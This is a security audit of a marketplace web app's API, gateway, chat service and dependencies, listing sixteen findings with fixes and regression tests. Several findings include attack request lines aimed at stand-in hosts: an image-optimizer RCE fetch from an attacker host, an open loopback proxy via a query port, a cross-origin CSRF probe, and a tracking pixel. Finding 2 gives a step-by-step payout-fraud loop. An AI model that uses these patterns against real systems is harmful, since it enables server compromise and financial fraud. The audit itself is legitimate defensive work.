# VYBE security audit (independent second opinion)

- **Date:** 2026-11-29 · **Branch:** `audit/2026-11-29` @ `67a3b95` · **Scope:** `src/app/api/**` (48 route files), `src/lib/auth.ts`, `src/proxy.ts`, `src/lib/api-helpers.ts`, `src/lib/serializers.ts`, `mini-services/chat-service/index.ts`, `next.config.ts`, `Caddyfile`, `prisma/schema.prisma`, dependency tree (`bun audit`).
- **Method:** I read every route handler and checked its object-level and function-level authorization. I confirmed findings against the running dev app at `http://localhost:3000` using the seeded demo accounts. Every probe was non-destructive. The only writes were `welcomeDone` on the demo guest, which was already set, and logging that guest out, which revokes the session only.
- **Not in scope:** client components, except the `next/image` call sites. I did not read `.env`, because access was denied.
- **Evidence tags:** **[probe]** = reproduced over HTTP or socket.io against :3000/:3003. **[code]** = verified by reading the source only.

## Summary

| # | Sev | Finding | Evidence |
|---|-----|---------|----------|
| 1 | P0 | Next.js 16.1.3 has critical advisories, including unauthenticated RCE in the Image Optimization API, and the app exposes the optimizer to any https host | code + probe + `bun audit` |
| 2 | P0 | Payment is simulated: any Luhn-valid card number becomes `PAID`, and host payouts are computed from those unpaid bookings | code |
| 3 | P1 | Caddy gateway `?XTransformPort=` reverse-proxies to **any** localhost port | code |
| 4 | P1 | Chat sockets survive logout, password reset, suspension and blocks, and keep receiving room traffic | probe |
| 5 | P1 | Without `TRUST_PROXY`, every client shares one rate-limit bucket, so 12 requests a minute lock the whole platform out of login | probe |
| 6 | P1 | Raw card PAN and CVC are posted to and handled by the app server | code |
| 7 | P2 | No CSRF defense beyond `SameSite=Lax`: no Origin check, and `text/plain` bodies are accepted | probe |
| 8 | P2 | `frame-ancestors` trusts the multi-tenant wildcards `*.z.ai` and `*.space-z.ai` in production | probe |
| 9 | P2 | Credential policy: per-email lockout DoS, no backoff, 8-character minimum, no breach check | code |
| 10 | P2 | Admin hardening: no MFA, no admin-action audit log, 7-day admin JWT | code |
| 11 | P2 | Email verification gates nothing, and password reset has no delivery path | code |
| 12 | P2 | Uploads keep EXIF/GPS and have no owner or delete path | code |
| 13 | P2 | Privacy (PDPL): public member lists, residual data after account deletion, emails written to logs | code |
| 14 | P2 | Arbitrary third-party image URLs in listings track viewers, and the optimizer acts as an open fetch proxy | probe |
| 15 | P2 | Small leaks: account-status oracle, `/api/auth/me` sent without `no-store`, verify token in a query string | code + probe |
| 16 | P2 | Other vulnerable dependencies: zod <4.6.6, sharp <0.35, postcss, picomatch | `bun audit` |

---

## P0

### 1. Next.js 16.1.3 with critical RCE advisories, and the image optimizer reachable for any https image
- **Evidence:**
  - The installed version is `next@16.1.3` (`node_modules/next/package.json`).
  - `bun audit` lists 4 criticals for this version:
    - GHSA-2xp9-vwfh-vxw4: RCE in Image Optimization via AVIF (<16.3.3)
    - GHSA-2464-fhr4-w9xw: RCE in Image Optimization via SVG (≤16.4.0)
    - GHSA-p293-qw3h-jr36: RCE on Windows-hosted servers (<16.3.3). This host is Windows.
    - GHSA-673q-mjm6-r5xr
  - It also lists highs for Proxy/Middleware bypass (GHSA-492v-c6pp-mqqv, GHSA-267c-6grr-h53f) and image-optimizer SSRF (GHSA-cjq9-62q9-8jv4).
  - `next.config.ts:24` sets `remotePatterns: [{ protocol: "https", hostname: "**" }]`.
  - **[probe]** `GET /_next/image?url=https%3A%2F%2Fwww.google.com%2Ffavicon.ico&w=64&q=75` returned `200 image/x-icon`. The unauthenticated optimizer fetches any public https host. Loopback was refused (400).
- **Exploit:** an anonymous attacker calls `/_next/image?url=https://attacker/evil.avif` (or `.svg`). The server fetches the file and decodes it with sharp/libvips. Per the advisories, that path gives code execution. A host can also upload a crafted image, and it is optimized through `/api/uploads/<id>`.
- **Impact:** full server compromise. That includes the SQLite DB, `AUTH_SECRET` (so session forgery for any user, admin included) and the uploads.
- **Fix:** upgrade to `next>=16.4.5`, the highest fixed bound in the list. Pin `remotePatterns` to your own image host or CDN, or set `images.unoptimized` and serve pre-processed images. Upgrade `sharp>=0.35.5`.
- **Rebuild rule:** the image pipeline only processes first-party objects. Remote URLs are never decoded server-side, and dependency CVEs block CI.
  - Test: CI runs `bun audit --audit-level=high` (or osv-scanner) and fails on any high or critical.
  - Test: an HTTP test asserts that `/_next/image?url=https://example.com/a.png` returns 400.

### 2. Simulated payments feed real host payouts, plus fake bookings and fake reviews
- **Evidence:**
  - `src/app/api/bookings/route.ts:196-206` validates the card by Luhn and expiry only.
  - `:318-329` writes `payment.status: "PAID"`. No processor exists, and the error copy even suggests `4242 4242 4242 4242` (`:197`).
  - Host balance is computed from bookings: `src/app/api/host/payouts/route.ts:130-145` sums the host share of `COMPLETED` bookings, and `:166-174` creates a payout.
  - The host can mark their own booking `COMPLETED` once the slot starts (`src/app/api/bookings/[id]/complete/route.ts:55-60,75-76`).
  - Any guest with a completed booking can review it (`src/app/api/experiences/[id]/reviews/route.ts:148-163`).
  - Accounts are free and unverified (finding 11).
- **Exploit:**
  1. A host registers a sock-puppet guest.
  2. The sock puppet books the host's approved listing with `4242…` at maximum guests and price.
  3. The slot starts. The host clicks complete and requests a payout.
  4. An admin approving payouts (`admin/payouts/[id]/route.ts:87-91`) pays out money that was never collected.

  The same loop mints 5-star reviews and inflates `bookingCount`/`popularity` (`bookings/route.ts:331-334`), which feed ranking.
- **Impact:** direct financial loss and marketplace-integrity fraud. As shipped, this is a launch blocker.
- **Fix:** integrate a real PSP using hosted fields or a payment sheet (Stripe or a Saudi provider such as Moyasar or HyperPay). Mark a booking `CONFIRMED` only from a verified PSP webhook. Compute payouts from settled PSP charges minus refunds and disputes, with a hold period. Require a verified email/phone before booking or hosting.
- **Rebuild rule:** a booking never becomes payable or payout-eligible without a signature-verified PSP webhook event, and payout balance is derived from a settled-charge ledger.
  - Test: POST a booking with a Luhn-valid card and no PSP confirmation, then assert the booking is not `CONFIRMED` and host payable balance stays 0.
  - Test: a forged webhook with a bad signature returns 400 and changes no row.

## P1

### 3. Gateway `?XTransformPort=*` is an open proxy to every loopback port
- **Evidence:**
  - `Caddyfile:2-14`: any request carrying `XTransformPort=<n>` is sent to `reverse_proxy localhost:{query.XTransformPort}`.
  - The client relies on it for chat (`src/components/vybe/views/MessagesView.tsx:32`).
  - The chat service's own rationale for its loopback bind, "nothing ever needs to reach this service off-box" (`mini-services/chat-service/index.ts:620-623`), is defeated by this rule.
  - **[code]** I confirmed this from the config only. Caddy is not running locally (`:81` refused the connection).
- **Exploit:** `GET http://<gateway>:81/anything?XTransformPort=3100` reaches the E2E server. The same works for 5555 (Prisma Studio), any DB admin, a dev MCP endpoint, or a cloud agent on localhost. The attacker controls the destination port.
- **Impact:** every internal-only service on the host is exposed (SSRF-equivalent). Severity is P0 if this file is the production gateway, which is the documented topology (`api-helpers.ts:489-491`).
- **Fix:** replace the rule with a fixed route, `handle /socket.io/* { reverse_proxy 127.0.0.1:3003 }`, and drop the query-port mechanism.
- **Rebuild rule:** the edge proxy uses a static allowlist of upstreams, and no request field selects an upstream host or port.
  - Test: a gateway smoke test asserts that `/?XTransformPort=3100` is answered by the app (or 404), never by the test server.

### 4. Revoked or suspended users keep receiving live DMs over open sockets
- **Evidence:**
  - `tokenVersion` and status are checked only at handshake (`chat-service/index.ts:213-218`) and on `message:send` (`:377-392`).
  - `join:conv` (`:302-314`), `typing` (`:527-542`) and `read` (`:553-589`) re-check participation only.
  - `message:new` is broadcast to the whole room (`:517`) with no per-recipient check.
  - Nothing disconnects sockets when admin suspend bumps `tokenVersion` (`src/app/api/admin/users/[id]/route.ts:46-51`), even though that comment promises it. Logout (`auth/logout/route.ts:21-24`), password reset (`auth/reset-password/route.ts:62-65`) and block (`users/[id]/block/route.ts:56`) do not disconnect sockets either.
  - **[probe]** (scratchpad `sockprobe.mjs`):
    1. The demo guest's socket joined conversation `cmx1ay28m018sc1ok5vsg8ytk`.
    2. The guest logged out. `/api/auth/me` with the old cookie then returned `data:null`, so HTTP revocation works.
    3. Maya's socket then emitted `typing`.
    4. The revoked socket was still `connected: true` and received **2** typing events. `message:new` uses the same room broadcast.
- **Exploit:** an attacker with a stolen session keeps a socket open. The victim resets their password, or an admin suspends the attacker, and the attacker keeps reading every new message in all joined conversations (up to 48) for as long as the socket lives. A blocked user keeps seeing typing and read receipts.
- **Impact:** confidentiality of private messages after the platform's own revocation controls fire.
- **Fix:** on every revocation event (logout, reset, password change, suspend, delete), publish to the chat service (Redis pub/sub or an internal HTTP hook) and call `io.in("user:<id>").disconnectSockets(true)`. On block, remove both users' sockets from the shared `conv:` rooms. Also re-verify `tokenVersion` in `join:conv`.
- **Rebuild rule:** session revocation is pushed to every realtime connection within 1s, and realtime auth uses the same session store as HTTP (Better Auth session table).
  - Test: connect socket A, revoke A's session over HTTP, emit from socket B into the room, and assert A receives nothing and is disconnected within 1s.

### 5. Default rate-limit key is global, so 12 requests a minute lock everyone out of login
- **Evidence:**
  - `clientIp()` returns the constant `"direct-untrusted"` unless `TRUST_PROXY=1` (`src/lib/api-helpers.ts:484-499`).
  - Login uses `rateLimit("login:"+clientIp, 12, 60_000)` (`auth/login/route.ts:21`). Register uses 8/min (`auth/register/route.ts:55`), forgot-password 30/15min (`auth/forgot-password/route.ts:48`), and public GETs 120/min (`experiences/route.ts:25`).
  - Preflight deliberately does not set `TRUST_PROXY` (`scripts/preflight.ts:143-147`).
  - **[probe]** 12 bad logins with random emails, then a correct login for `maya@vybe.io` with a spoofed `X-Forwarded-For`, returned `429 "Too many attempts. Try again in 19s"`.
- **Exploit:** one script sending 1 bad login every 5 seconds keeps login unavailable for every user. The same works for sign-up, password reset and the browse API.
- **Impact:** platform-wide denial of service on authentication with negligible attacker cost. The limiter is also per-process memory (`:444`), so it resets on restart and does not work across instances.
- **Fix:** derive client IP from a trusted proxy hop, and fail startup in production if that is not configured. Never fall back to a shared key. Move buckets to a shared store (Redis or Upstash). Key auth limits on (IP) plus (account) with exponential backoff.
- **Rebuild rule:** the rate limiter is keyed on a trusted client IP plus account, stored in a shared store, and production boot fails without a trusted-proxy config.
  - Test: 50 failed logins from IP A, then assert a correct login from IP B succeeds while IP A gets 429.

### 6. Raw PAN and CVC transit the app server (PCI DSS scope)
- **Evidence:**
  - `src/app/api/bookings/route.ts:118-125`: `cardSchema` accepts `number`, `cvc` and `expiry` in the JSON body.
  - Only `cardLast4` and `cardBrand` are persisted (`:323-326`).
  - The parsed body is in memory for the whole request, and any unexpected error is logged with `console.error("[api-error]", e)` (`api-helpers.ts:435`).
- **Exploit:** any server compromise (finding 1), request logging at a proxy or APM, or a future debug log captures full card data.
- **Impact:** puts the whole app in PCI DSS SAQ-D scope, and creates a card-data breach exposure.
- **Fix:** card data must never touch VYBE servers. Use PSP hosted fields or a payment sheet and send only a PSP token or intent id.
- **Rebuild rule:** the API schema for bookings has no PAN or CVC fields.
  - Test: a schema/contract test asserts the booking endpoint rejects or strips any `card.number`/`cvc` key.
  - Test: a log-scrub test greps test-run logs for 13-19 digit Luhn sequences.

## P2

### 7. CSRF relies only on SameSite=Lax
- **Evidence:**
  - No route or the proxy checks `Origin` or `Sec-Fetch-Site`, or enforces `Content-Type: application/json` (no hits in `src/`).
  - Handlers call `req.json()` whatever the content type.
  - The cookie is `SameSite=lax` (`src/lib/auth.ts:56-63`).
  - **[probe]** `PATCH /api/profile` with `Content-Type: text/plain` and `Origin: https://evil.example` returned `{"ok":true,"data":{"updated":true}}`.
- **Exploit:** a same-site page (any sibling subdomain of the production domain, or an XSS on one) can submit a CORS "simple" request. Examples: `text/plain` POSTs that cancel bookings (`bookings/[id]` PATCH), start conversations, join communities or request payouts. Lax blocks this from cross-site pages in current browsers, but that is the only layer.
- **Fix:** in the proxy, for mutating `/api/*`, require `Origin` to be in an allowlist (or `Sec-Fetch-Site: same-origin`) and `Content-Type: application/json`.
- **Rebuild rule:** the Hono API has CSRF middleware (Origin allowlist plus a JSON content type), and Better Auth `trustedOrigins` is set.
  - Test: a POST with `Origin: https://evil.example` returns 403, and a POST with `text/plain` returns 415.

### 8. `frame-ancestors` trusts third-party multi-tenant wildcards in production
- **Evidence:** `src/proxy.ts:238-240` allows `https://*.z.ai https://*.space-z.ai` in the **prod** branch. **[probe]** I observed the header on `/`.
- **Exploit:** any site published on those platforms can frame VYBE for clickjacking. `SameSite=Lax` currently keeps the session cookie out of third-party iframes, which limits the impact. Any move to `SameSite=None`, for example for embeds, makes this one-click booking cancellation.
- **Fix:** production `frame-ancestors 'none'` (or `'self'`), and send `X-Frame-Options: DENY` as well.
- **Rebuild rule:** production CSP has `frame-ancestors 'none'`.
  - Test: a header test on `/` in a production build asserts that exact directive.

### 9. Credential and brute-force policy
- **Evidence:**
  - Per-email login bucket of 10/min (`auth/login/route.ts:31`) with no backoff or lockout escalation.
  - Password rule is `min(8).max(72)` with no breach or blocklist check (`auth/register/route.ts:19`, `auth/reset-password/route.ts:25`, `profile/route.ts:39-43`).
- **Exploit:**
  - An attacker can keep a chosen victim locked out by sending 10 wrong passwords a minute to their email (targeted DoS).
  - With `TRUST_PROXY=1` and rotating IPs, an online guess rate of about 14k a day per account works against passwords like `Password1`.
- **Fix:** exponential backoff per account, with a CAPTCHA or proof-of-work step after N failures instead of a hard lock. Add an HIBP k-anonymity check and passkeys/2FA.
- **Rebuild rule:** auth uses Better Auth rate limits with a shared store, plus a breached-password check.
  - Test: registering with `password123` is rejected.
  - Test: the 11th failed login is delayed or challenged, not hard-locked for the legitimate user.

### 10. Admin surface: no MFA, no audit trail, long-lived session
- **Evidence:**
  - Admin auth is the same 7-day JWT (`auth.ts:29,53`) with a sliding renewal (`auth.ts:75-97`). There is no step-up or MFA.
  - The schema has no admin-action log model (`prisma/schema.prisma`, models at lines 14-431). Only reports carry `resolvedBy*`.
  - Suspensions, listing approvals, review and post deletions, and payout approvals (`admin/payouts/[id]/route.ts:87-91`) record no actor.
  - The seeded admin password is public (README "Demo accounts", `scripts/seed.ts:97`). Seeding refuses to run in production (`scripts/seed.ts:58`).
- **Impact:** a phished or stolen admin cookie can approve payouts for a week with no forensic trail (OWASP A09).
- **Fix:** require TOTP or a passkey for the ADMIN role, re-authenticate for payouts and suspensions, use a 12h admin session, and keep an append-only `AdminAuditLog` (actor, action, target, before/after, IP, time).
- **Rebuild rule:** every admin mutation writes an audit row in the same transaction, and admin routes require a 2FA-verified session.
  - Test: approve a payout, then assert exactly one audit row with the actor id.
  - Test: an admin session without 2FA gets 403 on `/admin/*`.

### 11. Email verification is decorative, and password reset cannot be delivered
- **Evidence:**
  - `auth/verify-email/route.ts:15-18` says verification "gates nothing". No route reads `emailVerifiedAt` except `/api/auth/me` and `resend`.
  - `auth/forgot-password/route.ts` never calls `sendMail`, and `sendMail` is a console transport (`src/lib/mailer.ts:53-69`).
- **Impact:** unlimited throwaway accounts feed finding 2 and review fraud. In production, users cannot reset passwords, which pushes resets into manual support, a social-engineering vector.
- **Fix:** gate booking, hosting, payouts, messaging new users and reviews on a verified email (or phone, for KSA). Wire a real transport for reset and verify.
- **Rebuild rule:** Better Auth `requireEmailVerification`, plus server-side checks on money and social write paths.
  - Test: an unverified user POSTing a booking or payout gets 403.

### 12. Uploads keep EXIF/GPS and are never owned or deleted
- **Evidence:** `src/app/api/uploads/route.ts:64-71` writes the raw buffer to `db/uploads/<uuid>.<ext>`. Nothing strips metadata, and no row records the owner. Account deletion (`profile/route.ts:175-240`) never removes files. GET is public (`uploads/[id]/route.ts:32-53`).
- **Impact:** a host's phone photo can publish home GPS coordinates and device serials to every viewer (a PDPL personal-data leak). Files persist after deletion requests.
- **Fix:** re-encode uploads (sharp `.rotate()` without `withMetadata`), store an `Upload{ownerId}` row, delete on account deletion, and put a size and dimension cap before decoding.
- **Rebuild rule:** uploads go to object storage via signed URLs, server-side re-encoding strips all metadata, and each upload has an owner FK with cascade delete.
  - Test: upload a JPEG with GPS EXIF, download it, and assert no EXIF/GPS tags remain.

### 13. Privacy and PDPL gaps
- **Evidence:**
  - Anonymous callers can list community members (`communities/[id]/members/route.ts:18-77`, no session). Community membership can reveal religion, health or other sensitive affiliations.
  - Account deletion keeps the user's message bodies, review text and their name inside other users' notification bodies (`bookings/route.ts:349`, `chat-service/index.ts:481-482`). It also keeps uploads (finding 12).
  - The mailer logs recipient emails on every send in every environment (`src/lib/mailer.ts:61-67`).
- **Fix:** restrict member lists to signed-in members, or offer an opt-out. On deletion, scrub or redact message and review bodies authored by the user (or document the retention basis), and purge their uploads. Log a hashed user id instead of the email. Publish a data inventory and retention schedule.
- **Rebuild rule:** a single `deleteUserData(userId)` job covers every table and bucket.
  - Test: seed a user with messages, uploads, reviews and notifications, run deletion, and grep the DB and bucket for their email, name and authored text. Expect zero hits beyond the documented allowlist.

### 14. Arbitrary third-party image URLs: viewer tracking and an open fetch proxy
- **Evidence:**
  - Listing images accept any `https://` URL (`experiences/route.ts:246-258`, `experiences/[id]/route.ts:151-161`).
  - CSP `img-src https:` (`proxy.ts:245`).
  - The optimizer proxies any host (finding 1, **[probe]**).
- **Exploit:** a host sets an image to `https://tracker.example/pixel?listing=…`. Every viewer's IP and User-Agent goes to the host's server, which is how a host can deanonymize guests. The optimizer path also makes VYBE's server fetch attacker URLs, which works as bandwidth amplification.
- **Fix:** allow only first-party uploads, ingested server-side from a URL with an SSRF-safe fetcher, and set CSP `img-src 'self' <cdn>`.
- **Rebuild rule:** listing image fields accept only first-party asset ids.
  - Test: PATCH a listing with `images:["https://evil.example/x.png"]` and assert 422.

### 15. Minor information leaks
- **Account-status oracle.** `POST /api/conversations` returns "User not found" for missing ids (`conversations/route.ts:179`) but "This account is unavailable" for suspended or deleted accounts (`:186`), despite the house 404-mask rule. **Fix:** use one message.
- **`/api/auth/me` sent without `no-store`.** It returns email and profile with no `Cache-Control` header (**[probe]**: none present). **Fix:** `Cache-Control: no-store` on every authenticated response.
- **Verify token in a query string.** The token rides in `/?verify=<raw>` (`auth/register/route.ts:117`), so it lands in browser history and access logs. It is soft today, but it will gate things after finding 11. **Fix:** put it in the URL fragment, or POST it from a landing page, and keep the 24h single-use.
- **Rebuild rule:** a test asserts every authenticated GET returns `Cache-Control: no-store`, and that 404 bodies are byte-identical for a missing user and a suspended one.

### 16. Other vulnerable dependencies
- **Evidence:** `bun audit` reports 100 advisories (4 critical, 55 high). Beyond Next.js, the runtime-relevant ones are:
  - `zod@4.3.5`, a direct dependency used on every request body: GHSA-mrhx-c7xc-m3w5, memory exhaustion on oversized constrained collections, <4.6.6.
  - `sharp@0.34.5`: libvips, libheif and librsvg CVEs, <0.35.5.
  - `postcss`, `picomatch` and `source-map-js`, which are build-time.
- **Fix:** `bun update next sharp zod`, then re-run `bun audit`.
- **Rebuild rule:** Renovate or Dependabot plus a CI audit gate that fails on high or critical; the lockfile is committed.
  - Test: the CI job itself.

---

## Controls that are GOOD and must be preserved

- **Secret hygiene:** fail-closed `AUTH_SECRET` (at least 32 characters, placeholder blocklist) at `src/lib/auth.ts:21-27`. The chat service fails fast too (`mini-services/chat-service/index.ts:43-45`).
- **Server-side session revocation over HTTP:** `tokenVersion` in the JWT is checked against the DB on every request (`src/lib/auth.ts:49-54,121-125`). It is bumped on logout, reset, password change, suspend and delete (`auth/logout/route.ts:21-24`, `auth/reset-password/route.ts:62-65`, `profile/route.ts:108-110,237`, `admin/users/[id]/route.ts:51`). **[probe]** confirmed.
- **Cookie flags:** `HttpOnly`, `SameSite=Lax`, and `Secure` in production (`src/lib/auth.ts:56-63`). **[probe]** confirmed.
- **Reset and verify tokens:** 256-bit CSPRNG, stored only as SHA-256 (`auth.ts:43-45`), with an atomic single-use claim (`auth/reset-password/route.ts:52-71`, `auth/verify-email/route.ts:60-78`). Verification never mints a session (`auth/verify-email/route.ts:15-17`). One live token per account (`auth/forgot-password/route.ts:73-82`).
- **Anti-enumeration:**
  - Generic register response on both branches (`auth/register/route.ts:67-74,145-151`).
  - Dummy-hash timing parity at cost 12 (`auth/login/route.ts:17,38-41`).
  - Legacy cost-10 rehash (`auth/login/route.ts:54-63`).
  - Byte-identical forgot-password response (`auth/forgot-password/route.ts:96-100`).
- **Dev token gate:** requires both an explicit opt-in and non-production (`src/lib/mailer.ts:31-33`).
- **Header trust:** `clientIp` refuses spoofable headers unless `TRUST_PROXY=1` (`src/lib/api-helpers.ts:484-499`). Keep the trust model and fix the fallback key (finding 5).
- **Error handling:** no stack or DB detail leaks (`src/lib/api-helpers.ts:416-437`).
- **PII whitelists in serializers:**
  - `HOST_SELECT` (`src/lib/serializers.ts:94-108`)
  - public profile (`users/[id]/route.ts:38-58`)
  - recent reviews (`reviews/recent/route.ts:51`)
  - host overview guest DTO (`host/overview/route.ts:64`)
  - admin column whitelist (`admin/overview/route.ts:91-95`)
- **Object-level authz, checked on every route:**
  - bookings GET and cancel (`bookings/[id]/route.ts:34-38,205`), amend (`bookings/[id]/amend/route.ts:51-53`), complete (`bookings/[id]/complete/route.ts:55-60`)
  - slots (`experiences/[id]/availability/route.ts:120,210,263`)
  - listing edit and delete (`experiences/[id]/route.ts:202,342`)
  - threads (`conversations/[id]/route.ts:61,238`, `conversations/[id]/archive/route.ts:37-38`)
  - posts (`posts/[id]/route.ts:95`, membership gate `communities/[id]/posts/route.ts:96-100`)
  - notifications scoped by `userId` (`notifications/route.ts:131-148`)
  - reviews only for own completed bookings (`experiences/[id]/reviews/route.ts:148-163`)
  - non-approved listings 404 for non-owners (`experiences/[id]/route.ts:53-71`)
- **Function-level authz:**
  - strict `requireRole` with no `isHost` bypass (`src/lib/auth.ts:137-148`), on every `admin/*` route and on `mission-control/route.ts:22`
  - host gates via `isHostRole` (`host/payouts/route.ts:23,102`, `uploads/route.ts:50`, `experiences/route.ts:288`)
  - admins cannot moderate admins or themselves (`admin/users/[id]/route.ts:28-34`)
- **Mass-assignment discipline:**
  - `role` is dropped from register, which forces GUEST (`auth/register/route.ts:16-27,81`)
  - content edits re-queue the listing to PENDING, with no self-approve and no resume of an admin lock (`experiences/[id]/route.ts:268-274,280-282,307-308`)
  - `becomeHost` is blocked after an admin demotion (`profile/route.ts:88-94`)
  - explicit field-by-field copies, never spreading the body (`profile/route.ts:79-102`)
- **Money and concurrency integrity:**
  - integer cents
  - user-scoped idempotency (`bookings/route.ts:178-193`)
  - conditional seat decrement (`bookings/route.ts:262-267`)
  - in-transaction re-reads on cancel and amend (`bookings/[id]/route.ts:75-86`)
  - payout `BEGIN IMMEDIATE` with a balance check (`host/payouts/route.ts:121-148`)
  - the raw payout destination is never stored (`host/payouts/route.ts:113-117`)
- **Uploads:** magic-byte sniffing with the client MIME ignored, a UUIDv4 name, and a size cap (`uploads/route.ts:30-45,62-71`). The UUID regex runs before any filesystem access, and responses send `nosniff` (`uploads/[id]/route.ts:24,37,44-50`). SVG is not accepted.
- **Edge guards:** body-size cap of 1MB JSON and 6MB upload, plus a mandatory Content-Length (`src/proxy.ts:262-291`). The CSP is nonce plus `strict-dynamic` with `object-src 'none'` and `base-uri 'self'` (`src/proxy.ts:232-253`). Also `poweredByHeader:false`, HSTS, nosniff and Referrer-Policy (`next.config.ts:13,64-75`).
- **Chat:**
  - cookie-only socket auth with `tokenVersion` at handshake and on send (`chat-service/index.ts:204-219,377-392`)
  - participant gates (`:306,344-348,532,564`)
  - two-direction block wall, also re-checked inside the transaction (`:358-371,416-425`)
  - per-user rate limits (`:125-154`)
  - loopback bind (`:620`)
  - same-origin handshake check (`:78-90`)
- **Injection:** all DB access goes through Prisma's parameterized API. The only raw SQL is constant: `api/route.ts:19` and `lib/db.ts:33`. The only `dangerouslySetInnerHTML` is static JSON-LD (`src/app/layout.tsx:110-127,148`).
- **Account deletion:** anonymize-and-lock, with token and session purge (`profile/route.ts:175-246`). Extend it per finding 13; do not replace it.
- **Seed safety:** the seed refuses `NODE_ENV=production` (`scripts/seed.ts:58-60`).
